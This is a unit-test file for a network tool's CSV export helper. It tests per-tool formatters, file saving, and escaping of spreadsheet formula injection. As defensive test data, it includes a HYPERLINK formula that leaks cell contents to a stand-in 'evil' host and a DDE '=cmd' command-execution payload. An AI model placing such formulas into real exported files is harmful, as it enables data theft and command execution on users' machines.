/**
 * Unit tests for the shared network-tool result export helper.
 *
 * Covers the per-tool CSV formatters (shape + escaping) and the save-dialog /
 * atomic-save plumbing (#10200), including the cancel (no path) and error paths.
 */
import { describe, it, expect, vi, beforeEach } from "vitest";
import type { ToastFailure } from "@/components/ui";
import { failureTo } from "@/test/toastFailure";
import { save } from "@tauri-apps/plugin-dialog";
import { saveExportFile } from "@/services/api";
import { toastSavedFile } from "@/utils/savedFileToast";
import {
  dnsRecordsToCsv,
  exportNetworkResults,
  openPortsToCsv,
  pingResultsToCsv,
  pingSweepResultsTable,
  portScanResultsToCsv,
  tableToCsv,
  tracerouteHopsToCsv,
} from "./exportResults";
import type { DnsRecord, OpenPort, PingResult, TracerouteHop } from "@/types/network";

vi.mock("@tauri-apps/plugin-dialog", () => ({ save: vi.fn() }));
vi.mock("@/services/api", () => ({ saveExportFile: vi.fn() }));
vi.mock("@/utils/savedFileToast", async (importOriginal) => ({
  ...(await importOriginal<typeof import("@/utils/savedFileToast")>()),
  toastSavedFile: vi.fn(),
}));
vi.mock("@/utils/frontendLog", () => ({ frontendLog: vi.fn() }));

const toastSuccess = vi.fn();
const toastError = vi.fn();
vi.mock("@/components/ui", () => ({
  toast: {
    success: (...a: unknown[]) => toastSuccess(...a),
    error: (...a: unknown[]) => toastError(...a),
    failure: (f: ToastFailure) => failureTo(toastError, f),
  },
}));

const mockedSave = vi.mocked(save);
const mockedSaveExportFile = vi.mocked(saveExportFile);

describe("network export CSV formatters", () => {
  it("serializes ping replies with a header row", () => {
    const results: PingResult[] = [
      { seq: 1, latencyMs: 12.5, ttl: 64, timedOut: false, tcpFallback: false },
      { seq: 2, timedOut: true, tcpFallback: true },
    ];
    expect(pingResultsToCsv(results)).toBe(
      "seq,latency_ms,ttl,timed_out,tcp_fallback\n1,12.5,64,false,false\n2,,,true,true\n"
    );
  });

  it("serializes traceroute hops with the router name and three RTT columns", () => {
    const hops: TracerouteHop[] = [
      { hop: 1, ip: "10.0.0.1", host: "gw.lan", rttMs: [1.1, 1.2, null] },
      { hop: 2, rttMs: [null, null, null] },
      // An agent from before #6835 echoes the address as `host`: no name.
      { hop: 3, ip: "10.0.0.3", host: "10.0.0.3", rttMs: [3, null, null] },
    ];
    expect(tracerouteHopsToCsv(hops)).toBe(
      "hop,host,name,rtt1_ms,rtt2_ms,rtt3_ms\n1,10.0.0.1,gw.lan,1.1,1.2,\n2,,,,,\n3,10.0.0.3,,3,,\n"
    );
  });

  it("serializes port-scan rows", () => {
    expect(
      portScanResultsToCsv([
        { host: "10.0.0.1", port: 22, state: "open", latencyMs: 3 },
        { host: "10.0.0.1", port: 80, state: "closed" },
      ])
    ).toBe(
      "host,port,service,state,latency_ms\n10.0.0.1,22,ssh,open,3\n10.0.0.1,80,http,closed,\n"
    );
  });

  it("exports sub-millisecond latencies unrounded (#4542)", () => {
    expect(
      pingResultsToCsv([{ seq: 1, latencyMs: 0.42, ttl: 64, timedOut: false, tcpFallback: false }])
    ).toBe("seq,latency_ms,ttl,timed_out,tcp_fallback\n1,0.42,64,false,false\n");
    expect(
      portScanResultsToCsv([{ host: "10.0.0.1", port: 22, state: "open", latencyMs: 0.087 }])
    ).toBe("host,port,service,state,latency_ms\n10.0.0.1,22,ssh,open,0.087\n");
    expect(
      tableToCsv(pingSweepResultsTable([{ host: "10.0.0.2", hostname: null, latencyMs: 0.5 }]))
    ).toBe("host,hostname,latency_ms\n10.0.0.2,,0.5\n");
  });

  it("serializes DNS records and quotes cells containing commas", () => {
    const records: DnsRecord[] = [
      { recordType: "A", name: "example.com", value: "93.184.216.34", ttl: 300 },
      { recordType: "TXT", name: "example.com", value: "v=spf1, -all", ttl: 60 },
    ];
    expect(dnsRecordsToCsv(records)).toBe(
      'type,name,value,ttl\nA,example.com,93.184.216.34,300\nTXT,example.com,"v=spf1, -all",60\n'
    );
  });
});

describe("CSV formula neutralisation (#4376)", () => {
  it("prefixes a single quote to string cells starting with = + - @", () => {
    expect(
      tableToCsv({
        columns: ["value"],
        rows: [["=1+1"], ["@SUM(A1)"], ["+cmd"], ["-2+3"]],
      })
    ).toBe("value\n'=1+1\n'@SUM(A1)\n'+cmd\n'-2+3\n");
  });

  it("neutralises leading TAB and CR, then applies RFC 4180 quoting", () => {
    expect(
      tableToCsv({
        columns: ["value"],
        rows: [["\tx"], ["\rx"], ['=HYPERLINK("http://evil/?"&A1,"click")']],
      })
    ).toBe('value\n\'\tx\n"\'\rx"\n"\'=HYPERLINK(""http://evil/?""&A1,""click"")"\n');
  });

  it("neutralises a remote-controlled DNS TXT value", () => {
    const records: DnsRecord[] = [
      { recordType: "TXT", name: "evil.example", value: "=cmd|' /C calc'!A0", ttl: 60 },
    ];
    expect(dnsRecordsToCsv(records)).toBe(
      "type,name,value,ttl\nTXT,evil.example,'=cmd|' /C calc'!A0,60\n"
    );
  });

  it("leaves numeric cells numeric, including negative numbers", () => {
    expect(
      tableToCsv({
        columns: ["latency_ms", "offset", "ok"],
        rows: [
          [-1.5, -42, true],
          [0, 3, false],
        ],
      })
    ).toBe("latency_ms,offset,ok\n-1.5,-42,true\n0,3,false\n");
  });

  it("leaves ordinary strings untouched", () => {
    expect(
      tableToCsv({ columns: ["host"], rows: [["example.com"], ["a=b"], ["10.0.0.1"], [""]] })
    ).toBe("host\nexample.com\na=b\n10.0.0.1\n\n");
  });
});

describe("exportNetworkResults", () => {
  beforeEach(() => {
    vi.clearAllMocks();
  });

  it("saves the content atomically to the chosen path and names the file (#10200)", async () => {
    mockedSave.mockResolvedValue("/tmp/ping-example.com.csv");
    await exportNetworkResults("ping-example.com", "seq\n1\n");

    expect(mockedSave).toHaveBeenCalledWith(
      expect.objectContaining({ defaultPath: "ping-example.com.csv" })
    );
    expect(mockedSaveExportFile).toHaveBeenCalledWith("/tmp/ping-example.com.csv", "seq\n1\n", {
      private: false,
      plainText: true,
    });
    expect(toastSavedFile).toHaveBeenCalledWith({
      title: "Saved the results “ping-example.com.csv”",
      path: "/tmp/ping-example.com.csv",
      testId: "network-export-saved",
    });
    expect(toastSuccess).not.toHaveBeenCalled();
    expect(toastError).not.toHaveBeenCalled();
  });

  it("sanitizes path-hostile characters in the suggested file name", async () => {
    mockedSave.mockResolvedValue(null);
    await exportNetworkResults("port-scan-10.0.0.0/24", "x");

    expect(mockedSave).toHaveBeenCalledWith(
      expect.objectContaining({ defaultPath: "port-scan-10.0.0.0_24.csv" })
    );
  });

  it("is a no-op with no toast when the dialog is cancelled", async () => {
    mockedSave.mockResolvedValue(null);
    await exportNetworkResults("ping-example.com", "seq\n1\n");

    expect(mockedSaveExportFile).not.toHaveBeenCalled();
    expect(toastSavedFile).not.toHaveBeenCalled();
    expect(toastError).not.toHaveBeenCalled();
  });

  it("toasts a recoverable error when the write fails", async () => {
    mockedSave.mockResolvedValue("/tmp/out.csv");
    mockedSaveExportFile.mockRejectedValue(new Error("disk full"));
    await exportNetworkResults("ping-example.com", "seq\n1\n");

    expect(toastError).toHaveBeenCalledTimes(1);
    expect(toastSavedFile).not.toHaveBeenCalled();
  });
});

describe("openPortsToCsv (#9808)", () => {
  it("writes one row per listening socket, a missing owner as empty cells", () => {
    const ports: OpenPort[] = [
      { protocol: "TCP", localAddr: "127.0.0.1:5432", pid: 1881, process: "postgres" },
      { protocol: "UDP", localAddr: "0.0.0.0:68", pid: null, process: null },
    ];
    expect(openPortsToCsv(ports)).toBe(
      "protocol,local_addr,pid,process\nTCP,127.0.0.1:5432,1881,postgres\nUDP,0.0.0.0:68,,\n"
    );
  });
});
